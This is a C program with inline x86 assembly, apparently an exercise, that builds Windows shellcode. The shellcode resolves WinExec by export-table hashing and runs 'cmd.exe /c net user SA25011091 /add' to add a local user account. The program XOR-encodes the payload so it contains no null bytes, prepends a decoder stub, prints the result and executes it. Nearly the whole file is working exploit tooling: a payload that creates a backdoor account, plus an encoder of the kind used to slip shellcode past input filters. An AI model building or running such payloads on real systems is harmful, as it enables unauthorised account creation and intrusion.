#include <stdio.h>
#include <string.h>
#include <windows.h>

#define MAX_OPCODE_LEN 4096

static void PrintStrCode(const unsigned char *buffer, int bufferSize) {
  int i;
  printf("/* %d=0x%x bytes */\n", bufferSize, bufferSize);
  for (i = 0; i < bufferSize; i++) {
    if ((i % 16) == 0) {
      if (i != 0)
        printf("\\\"\\n\"");
      else
        printf("\"");
    }
    printf("\\x%.2x", buffer[i] & 0xff);
  }
  printf("\";\n");
}

static int GetProcOpcode(unsigned char *funPtr, unsigned char *opcodeBuffer) {
  const unsigned char marker[8] = {0x90, 0x90, 0x90, 0x90,
                                   0x90, 0x90, 0x90, 0x90};
  unsigned char *p = funPtr;
  int i;

  for (i = 0; i < MAX_OPCODE_LEN - 8; i++) {
    if (memcmp(p + i, marker, 8) == 0) {
      p += i + 8;
      break;
    }
  }
  if (i >= MAX_OPCODE_LEN - 8)
    return 0;

  for (i = 0; i < MAX_OPCODE_LEN - 8; i++) {
    if (memcmp(p + i, marker, 8) == 0)
      break;
  }
  if (i >= MAX_OPCODE_LEN - 8)
    return 0;

  memcpy(opcodeBuffer, p, i);
  return i;
}

static unsigned char FindXorByte(const unsigned char *buffer, int bufferLen) {
  int i, j;
  for (i = 0xff; i > 0; i--) {
    int ok = 1;
    for (j = 0; j < bufferLen; j++) {
      if (((unsigned char)(buffer[j] ^ (unsigned char)i)) == 0) {
        ok = 0;
        break;
      }
    }
    if (ok)
      return (unsigned char)i;
  }
  return 0;
}

static int XorEncode(unsigned char *buffer, int bufferLen,
                     unsigned char xorByte) {
  int i;
  if (xorByte == 0)
    return 0;
  for (i = 0; i < bufferLen; i++)
    buffer[i] ^= xorByte;
  return bufferLen;
}

static int ContainsNull(const unsigned char *buffer, int bufferLen) {
  int i;
  for (i = 0; i < bufferLen; i++) {
    if (buffer[i] == 0)
      return 1;
  }
  return 0;
}

static void doShellcode(void *code) {
  __asm {
      call vul_function
      mov eax, code
      jmp eax
    vul_function:
      ret
  }
}

// Returns a code address inside this function so GetProcOpcode() can find the
// NOP markers.
#pragma optimize("", off)
#pragma inline_depth(0)
unsigned long doCommandLineAsm() {
  unsigned long myAddress = 0;

  __asm {
    ; Get an address inside this function (EIP trick).
    jmp near next_call
  proc001:
    ret
  next_call:
    call proc001
    mov eax, [esp-4]
    mov myAddress, eax

    ; Do NOT execute the payload while extracting it.
    jmp short end_sc

    ; begin marker (8 NOPs)
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90

    xor eax, eax
    push eax

    ; "cmd.exe /c net user SA25011091 /add"
    push 0x00646461
    push 0x2f203139
    push 0x30313130
    push 0x35324153
    push 0x20726573
    push 0x75207465
    push 0x6e20632f
    push 0x20657865
    push 0x2e646d63
    mov ebx, esp

    ; resolve WinExec / ExitProcess by hash
    push 0x4fd18963  ; ExitProcess
    push 0x01a22f51  ; WinExec

    pop edx
    call find_func
    mov esi, eax

    pop edx
    call find_func
    mov edi, eax

    xor eax, eax
    push eax
    push ebx
    call esi
    push eax
    call edi

  find_func:
    mov eax, fs:[30h]
    mov eax, [eax+0Ch]
    mov eax, [eax+14h]
    mov eax, [eax]
    mov eax, [eax]
    mov ebx, [eax+10h]

    mov eax, [ebx+3Ch]
    add eax, ebx
    mov eax, [eax+78h]
    add eax, ebx

    mov ecx, [eax+18h]
    mov esi, [eax+20h]
    add esi, ebx
    mov edi, [eax+24h]
    add edi, ebx
    mov ebp, [eax+1Ch]
    add ebp, ebx

  find_loop:
    test ecx, ecx
    jz not_found
    dec ecx
    mov eax, [esi+ecx*4]
    add eax, ebx

    push esi
    push edi
    push ebp
    push ecx

    mov esi, eax
    call hash_proc

    pop ecx
    pop ebp
    pop edi
    pop esi

    cmp eax, edx
    jne find_loop

    movzx eax, word ptr [edi+ecx*2]
    mov eax, [ebp+eax*4]
    add eax, ebx
    ret

  not_found:
    xor eax, eax
    ret

  hash_proc:
    push edx
    xor edx, edx
    cld
  hash_next:
    lodsb
    test al, al
    jz hash_done
    ror edx, 7
    movzx eax, al
    add edx, eax
    jmp hash_next
  hash_done:
    mov eax, edx
    pop edx
    ret

    ; end marker (8 NOPs)
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90
    _emit 0x90

  end_sc:
  }

  return myAddress;
}
#pragma inline_depth(255)
#pragma optimize("", on)

int main() {
  unsigned char opcodeBuff[MAX_OPCODE_LEN + 1];
  unsigned char encoded[MAX_OPCODE_LEN + 1];
  unsigned char shellcode[MAX_OPCODE_LEN + 64];
  int opcodeLen;
  unsigned char xorByte;

  memset(opcodeBuff, 0, sizeof(opcodeBuff));
  memset(encoded, 0, sizeof(encoded));
  memset(shellcode, 0, sizeof(shellcode));

  opcodeLen = GetProcOpcode((unsigned char *)doCommandLineAsm(), opcodeBuff);
  if (opcodeLen <= 0) {
    puts("Failed to extract opcode bytes.");
    return 1;
  }

  puts("Raw shellcode:");
  PrintStrCode(opcodeBuff, opcodeLen);

  xorByte = FindXorByte(opcodeBuff, opcodeLen);
  if (xorByte == 0) {
    puts("Failed to find XOR byte.");
    return 1;
  }

  memcpy(encoded, opcodeBuff, opcodeLen);
  if (!XorEncode(encoded, opcodeLen, xorByte)) {
    puts("XOR encode failed.");
    return 1;
  }

  // Decoder stubs (decode-in-place), patched with length + xor key.
  // decode1: for len < 256, length in CL
  unsigned char decode1[] = {0xEB, 0x0E, 0x5B, 0x53, 0x4B, 0x33, 0xC9,
                             0xB1, 0xAA, 0x80, 0x34, 0x0B, 0xBB, 0xE2,
                             0xFA, 0xC3, 0xE8, 0xED, 0xFF, 0xFF, 0xFF};
  // decode2: for len >= 256, length in CX (word)
  unsigned char decode2[] = {0xEB, 0x10, 0x5B, 0x53, 0x4B, 0x33, 0xC9, 0x66,
                             0xB9, 0xAA, 0xAA, 0x80, 0x34, 0x0B, 0xBB, 0xE2,
                             0xFA, 0xC3, 0xE8, 0xEB, 0xFF, 0xFF, 0xFF};

  int stubLen = 0;
  if (opcodeLen < 256) {
    decode1[8] = (unsigned char)opcodeLen;
    decode1[12] = xorByte;
    memcpy(shellcode, decode1, sizeof(decode1));
    stubLen = (int)sizeof(decode1);
  } else {
    decode2[9] = (unsigned char)(opcodeLen & 0xff);
    decode2[10] = (unsigned char)((opcodeLen >> 8) & 0xff);
    decode2[14] = xorByte;
    memcpy(shellcode, decode2, sizeof(decode2));
    stubLen = (int)sizeof(decode2);
  }
  memcpy(shellcode + stubLen, encoded, opcodeLen);

  puts("\nPractical shellcode (decoder + encoded payload):");
  printf("XorByte=0x%.2x\n", xorByte);
  PrintStrCode(shellcode, stubLen + opcodeLen);

  if (ContainsNull(shellcode, stubLen + opcodeLen)) {
    puts("\nWarning: final shellcode still contains 0x00 bytes (check command "
         "string / environment).");
  } else {
    puts("\nSuccess: final shellcode contains no 0x00 bytes.");
  }

  puts("\nExecuting practical shellcode (requires Administrator privileges to "
       "add a user)...");
  doShellcode(shellcode);

  return 0;
}
